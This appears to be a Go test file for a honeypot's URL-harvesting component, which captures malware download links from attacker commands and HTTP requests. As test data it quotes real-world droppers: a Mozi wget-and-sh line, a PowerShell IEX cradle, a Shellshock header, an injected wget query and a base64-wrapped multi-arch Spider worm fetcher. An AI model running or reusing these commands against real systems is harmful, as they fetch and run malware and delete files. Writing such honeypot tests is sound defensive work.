package holodeck

import (
	"bytes"
	"context"
	"encoding/base64"
	"net/http"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/env/windows11"
	"github.com/tstromberg/confuSSHion/pkg/fetch"
	"github.com/tstromberg/confuSSHion/pkg/store"
	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

type fakeURLFetcher struct {
	mu      sync.Mutex
	calls   []string
	replies map[string]*fetch.Response
}

func (f *fakeURLFetcher) Get(_ context.Context, rawURL, _ string) (*fetch.Response, error) {
	f.mu.Lock()
	f.calls = append(f.calls, rawURL)
	resp := f.replies[rawURL]
	f.mu.Unlock()
	if resp == nil {
		return &fetch.Response{URL: rawURL, Code: http.StatusNotFound, Status: "404 Not Found"}, nil
	}
	return resp, nil
}

func (f *fakeURLFetcher) fetched() []string {
	f.mu.Lock()
	defer f.mu.Unlock()
	return slices.Clone(f.calls)
}

func TestHarvestInputURLsOnFailedWindowsNT4Command(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if cErr := st.Close(); cErr != nil {
			t.Errorf("close store: %v", cErr)
		}
	})

	nt4, err := windows11.NewNT40(nil, windows11.Config{})
	if err != nil {
		t.Fatalf("NewNT40: %v", err)
	}

	const moziURL = "http://202.163.81.40:59842/Mozi.m"
	payload := append([]byte("\x7fELF"), bytes.Repeat([]byte("MOZI-PAYLOAD"), 16)...)
	fetcher := &fakeURLFetcher{
		replies: map[string]*fetch.Response{
			moziURL: {URL: moziURL, Code: http.StatusOK, Status: "200 OK", Body: payload},
		},
	}

	type sampleCall struct {
		path, sourceURL string
		data            []byte
	}
	var mu sync.Mutex
	var samples []sampleCall

	h := New(Config{
		Store:   st,
		Env:     nt4,
		Fetcher: fetcher,
		OnSample: func(p, srcURL string, _, data []byte) {
			mu.Lock()
			samples = append(samples, sampleCall{path: p, sourceURL: srcURL, data: slices.Clone(data)})
			mu.Unlock()
		},
	})

	// Exact command from incident http-836b83422f42-3ea7 targeting Windows NT 4.0.
	cmd := "rm -rf /tmp/*;wget " + moziURL + " -O /tmp/netgear;sh netgear"
	res := h.Exec(ctx, &ExecRequest{
		AuthMethod: "http/unrouted-injection",
		User:       "root",
		RemoteAddr: "202.163.81.40:7320",
		LocalAddr:  "162.35.111.214:80",
		Cmd:        cmd,
		StartTime:  time.Now().UTC(),
	})
	h.WaitURLFetches()

	// Simulation on NT 4.0 still rejects the Linux command authentically.
	if res.ExitCode == 0 || !strings.Contains(res.Stderr, "not recognized") {
		t.Errorf("expected NT4 cmd failure, got exit=%d stdout=%q stderr=%q", res.ExitCode, res.Stdout, res.Stderr)
	}

	// Out-of-band harvester fetched Mozi.m and submitted it to OnSample (Atomdrift) + SampleRefs.
	if got := fetcher.fetched(); !slices.Equal(got, []string{moziURL}) {
		t.Fatalf("fetched URLs = %v, want [%s]", got, moziURL)
	}
	mu.Lock()
	defer mu.Unlock()
	if len(samples) != 1 || samples[0].path != "Mozi.m" || samples[0].sourceURL != moziURL || !bytes.Equal(samples[0].data, payload) {
		t.Fatalf("OnSample calls = %+v, want Mozi.m from %s", samples, moziURL)
	}
	refs, err := st.ListSampleRefsBySession(ctx, res.SID)
	if err != nil {
		t.Fatalf("ListSampleRefsBySession: %v", err)
	}
	if len(refs) != 1 || refs[0].Op != "url-fetch" || refs[0].Path != "Mozi.m" {
		t.Errorf("session sample refs = %+v, want 1 url-fetch ref for Mozi.m", refs)
	}
}

func TestHarvestIEXOnPersonaWithoutPowerShell(t *testing.T) {
	nt4, err := windows11.NewNT40(nil, windows11.Config{})
	if err != nil {
		t.Fatalf("NewNT40: %v", err)
	}
	const payloadURL = "https://93.184.216.34/stage.ps1"
	payload := bytes.Repeat([]byte("Write-Output 'captured'\r\n"), 3)
	fetcher := &fakeURLFetcher{replies: map[string]*fetch.Response{
		payloadURL: {URL: payloadURL, Code: http.StatusOK, Body: payload},
	}}
	var got sample
	h := New(Config{
		Env: nt4, Fetcher: fetcher,
		OnSample: func(p, sourceURL string, _, data []byte) {
			got = sample{path: p, url: sourceURL, data: string(data)}
		},
	})

	res := h.Exec(t.Context(), &ExecRequest{
		AuthMethod: "http/unrouted-injection",
		RemoteAddr: "203.0.113.9:1234",
		Cmd:        `IEX (New-Object Net.WebClient).DownloadString('` + payloadURL + `')`,
	})
	h.WaitURLFetches()

	if res.ExitCode == 0 || !strings.Contains(res.Stderr, "not recognized") {
		t.Errorf("NT4 IEX response exit=%d stdout=%q stderr=%q", res.ExitCode, res.Stdout, res.Stderr)
	}
	if got.path != "stage.ps1" || got.url != payloadURL || got.data != string(payload) {
		t.Errorf("IEX sample = %+v", got)
	}
}

func TestHarvestHTTPRequestURLsFilteringAndDedupe(t *testing.T) {
	ctx := t.Context()
	nt4, err := windows11.NewNT40(nil, windows11.Config{})
	if err != nil {
		t.Fatalf("NewNT40: %v", err)
	}

	const (
		encodedURL    = "http://202.163.81.40:59842/stage1.sh"
		bodyURL       = "https://93.184.216.34/drop/bot.elf"
		shellshockURL = "http://93.184.216.34:8080/ss.sh"
		tinyURL       = "http://93.184.216.34/tiny.txt"
	)
	bigPayload := bytes.Repeat([]byte("A"), 64)
	fetcher := &fakeURLFetcher{
		replies: map[string]*fetch.Response{
			encodedURL:    {URL: encodedURL, Code: http.StatusOK, Body: bigPayload},
			bodyURL:       {URL: bodyURL, Code: http.StatusOK, Body: bigPayload},
			shellshockURL: {URL: shellshockURL, Code: http.StatusOK, Body: bigPayload},
			tinyURL:       {URL: tinyURL, Code: http.StatusOK, Body: []byte("too small")},
		},
	}

	var mu sync.Mutex
	var uploaded []string
	h := New(Config{
		Env:     nt4,
		Fetcher: fetcher,
		OnSample: func(p, srcURL string, _, _ []byte) {
			mu.Lock()
			uploaded = append(uploaded, p+"@"+srcURL)
			mu.Unlock()
		},
	})

	// 1. Encoded query URL + body URL + Shellshock header URL should all be fetched;
	// private/loopback/doc/XML/self-host/normal-UA URLs must be ignored.
	h.RecordRequest(ctx, &webapp.RequestRecord{
		TS:         time.Now().UTC(),
		Protocol:   "http",
		RemoteAddr: "202.163.81.40:1234",
		LocalAddr:  "162.35.111.214:80",
		Host:       "162.35.111.214",
		Method:     http.MethodPost,
		Target:     "/setup.cgi?cmd=wget+http%3A%2F%2F202.163.81.40%3A59842%2Fstage1.sh&self=http://162.35.111.214/me&priv=http://10.0.0.5/a&doc=http://198.51.100.1/b",
		Headers: http.Header{
			"User-Agent":    []string{"Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)"},
			"X-Exploit-Hdr": []string{"() { :; }; wget " + shellshockURL},
		},
		Body: []byte(`<env xmlns="http://schemas.xmlsoap.org/soap/envelope/">` + bodyURL + `</env>`),
	})
	// 2. Duplicate request with encodedURL must be deduplicated, and forward-proxy
	// targets starting with http:// must be ignored.
	h.RecordRequest(ctx, &webapp.RequestRecord{
		TS:         time.Now().UTC(),
		Protocol:   "http",
		RemoteAddr: "202.163.81.40:1235",
		LocalAddr:  "162.35.111.214:80",
		Method:     http.MethodGet,
		Target:     "http://93.184.216.34/forward-proxy-probe",
	})
	h.RecordRequest(ctx, &webapp.RequestRecord{
		TS:         time.Now().UTC(),
		Protocol:   "http",
		RemoteAddr: "202.163.81.40:1236",
		LocalAddr:  "162.35.111.214:80",
		Method:     http.MethodGet,
		Target:     "/again?u=" + encodedURL + "&tiny=" + tinyURL,
	})
	h.WaitURLFetches()

	got := fetcher.fetched()
	slices.Sort(got)
	wantFetched := []string{encodedURL, tinyURL, shellshockURL, bodyURL}
	slices.Sort(wantFetched)
	if !slices.Equal(got, wantFetched) {
		t.Errorf("fetched URLs = %v, want %v", got, wantFetched)
	}

	mu.Lock()
	gotUploaded := slices.Clone(uploaded)
	mu.Unlock()
	slices.Sort(gotUploaded)
	wantUploaded := []string{
		"bot.elf@" + bodyURL,
		"ss.sh@" + shellshockURL,
		"stage1.sh@" + encodedURL,
	}
	if !slices.Equal(gotUploaded, wantUploaded) {
		t.Errorf("uploaded samples = %v, want %v", gotUploaded, wantUploaded)
	}

	// 3. Schemeless `wget <public-ip>/<path>` commands are normalized to http:// and harvested too.
	const jawsURL = "http://102.220.163.30/jaws"
	fetcher.replies[jawsURL] = &fetch.Response{URL: jawsURL, Code: http.StatusOK, Body: bigPayload}
	h.harvestInputURLs(ctx, nil, "cd /tmp;rm -rf *;wget 102.220.163.30/jaws;sh /tmp/jaws", "wget 102.220.163.30/jaws", time.Second)
	h.WaitURLFetches()
	if !slices.Contains(fetcher.fetched(), jawsURL) {
		t.Errorf("expected schemeless wget URL %q to be harvested, got %v", jawsURL, fetcher.fetched())
	}
}

func TestHarvestBase64ParameterizedDropperOnWindows(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() }) //nolint:errcheck // test cleanup

	nt351, err := windows11.NewNT351(nil, windows11.Config{})
	if err != nil {
		t.Fatalf("NewNT351: %v", err)
	}

	// Real-world multi-arch Spider worm dropper wrapped in base64 (incident http-b602ced25eb5-8a07).
	script := `a=X316b;b=0eda;echo $a$b;A=$(uname -m);B=;case $A in x86_64|amd64)A=x86_64;;i?86)A=x86;;armv7*)A=armv7l;;armv6*)A=armv6l;;aarch64|arm64)A=aarch64;;mips*)A=mips;B=mipsel;;ppc*)A=powerpc;;esac;for X in $A $B;do rm -f /dev/.sp;wget -qO /dev/.sp http://45.198.224.34:48180/spider.$X||curl -fsSL -o /dev/.sp http://45.198.224.34:48180/spider.$X;done`
	cmd := "echo " + base64.StdEncoding.EncodeToString([]byte(script)) + "|base64 -d|sh"

	elf64 := append([]byte("\x7fELF\x02\x01\x01"), bytes.Repeat([]byte("SPIDER"), 16)...)
	const x64URL = "http://45.198.224.34:48180/spider.x86_64"
	const x86URL = "http://45.198.224.34:48180/spider.x86"
	fetcher := &fakeURLFetcher{
		replies: map[string]*fetch.Response{
			x64URL: {URL: x64URL, Code: http.StatusOK, Status: "200 OK", Body: elf64},
			x86URL: {URL: x86URL, Code: http.StatusOK, Status: "200 OK", Body: elf64},
		},
	}

	var mu sync.Mutex
	var uploaded []string
	h := New(Config{
		Store:   st,
		Env:     nt351,
		Fetcher: fetcher,
		OnSample: func(p, srcURL string, _, _ []byte) {
			mu.Lock()
			uploaded = append(uploaded, p+"@"+srcURL)
			mu.Unlock()
		},
	})

	res := h.Exec(ctx, &ExecRequest{
		AuthMethod: "http/openwrt-webapi",
		User:       "root",
		RemoteAddr: "124.152.241.3:41234",
		LocalAddr:  "74.208.253.60:80",
		Cmd:        cmd,
		StartTime:  time.Now().UTC(),
	})
	h.WaitURLFetches()

	got := fetcher.fetched()
	wantFetched := []string{
		"http://45.198.224.34:48180/spider.x86_64",
		"http://45.198.224.34:48180/spider.x86",
		"http://45.198.224.34:48180/spider.armv7l",
		"http://45.198.224.34:48180/spider.armv6l",
	}
	slices.Sort(got)
	slices.Sort(wantFetched)
	if !slices.Equal(got, wantFetched) {
		t.Fatalf("fetched = %v, want %v", got, wantFetched)
	}
	for _, u := range got {
		if strings.Contains(u, "$") {
			t.Errorf("unexpanded variable URL fetched: %q", u)
		}
	}

	mu.Lock()
	gotUploaded := slices.Clone(uploaded)
	mu.Unlock()
	if !slices.Contains(gotUploaded, "spider.x86_64@"+x64URL) || !slices.Contains(gotUploaded, "spider.x86@"+x86URL) {
		t.Errorf("uploaded = %v, want spider.x86_64 and spider.x86", gotUploaded)
	}

	events, err := st.ListEvents(ctx, res.SID)
	if err != nil {
		t.Fatal(err)
	}
	xferCount := 0
	for _, ev := range events {
		if ev.Kind == "xfer" && strings.Contains(ev.Output, "tool=url-fetch") {
			xferCount++
		}
	}
	if xferCount != len(wantFetched) {
		t.Errorf("url-fetch xfer events = %d, want %d (events=%+v)", xferCount, len(wantFetched), events)
	}
}

func TestExtractInputURLsSkipsUnexpandedVariables(t *testing.T) {
	// Unknown variable must never be fetched literally.
	if got := extractInputURLs("wget http://45.198.224.34/bot.$UNKNOWN", nil); len(got) != 0 {
		t.Errorf("unknown var expanded to %v, want empty", got)
	}
	// Direct for-loop and $(uname -m) templates expand cleanly.
	gotFor := extractInputURLs(`for a in mips arm7; do wget http://45.198.224.34/b.$a; done`, nil)
	if !slices.Equal(gotFor, []string{"http://45.198.224.34/b.mips", "http://45.198.224.34/b.arm7"}) {
		t.Errorf("for-loop URLs = %v", gotFor)
	}
	gotUname := extractInputURLs(`wget http://45.198.224.34/p.$(uname -m)`, nil)
	if len(gotUname) != 4 || gotUname[0] != "http://45.198.224.34/p.x86_64" {
		t.Errorf("uname -m URLs = %v", gotUname)
	}
}
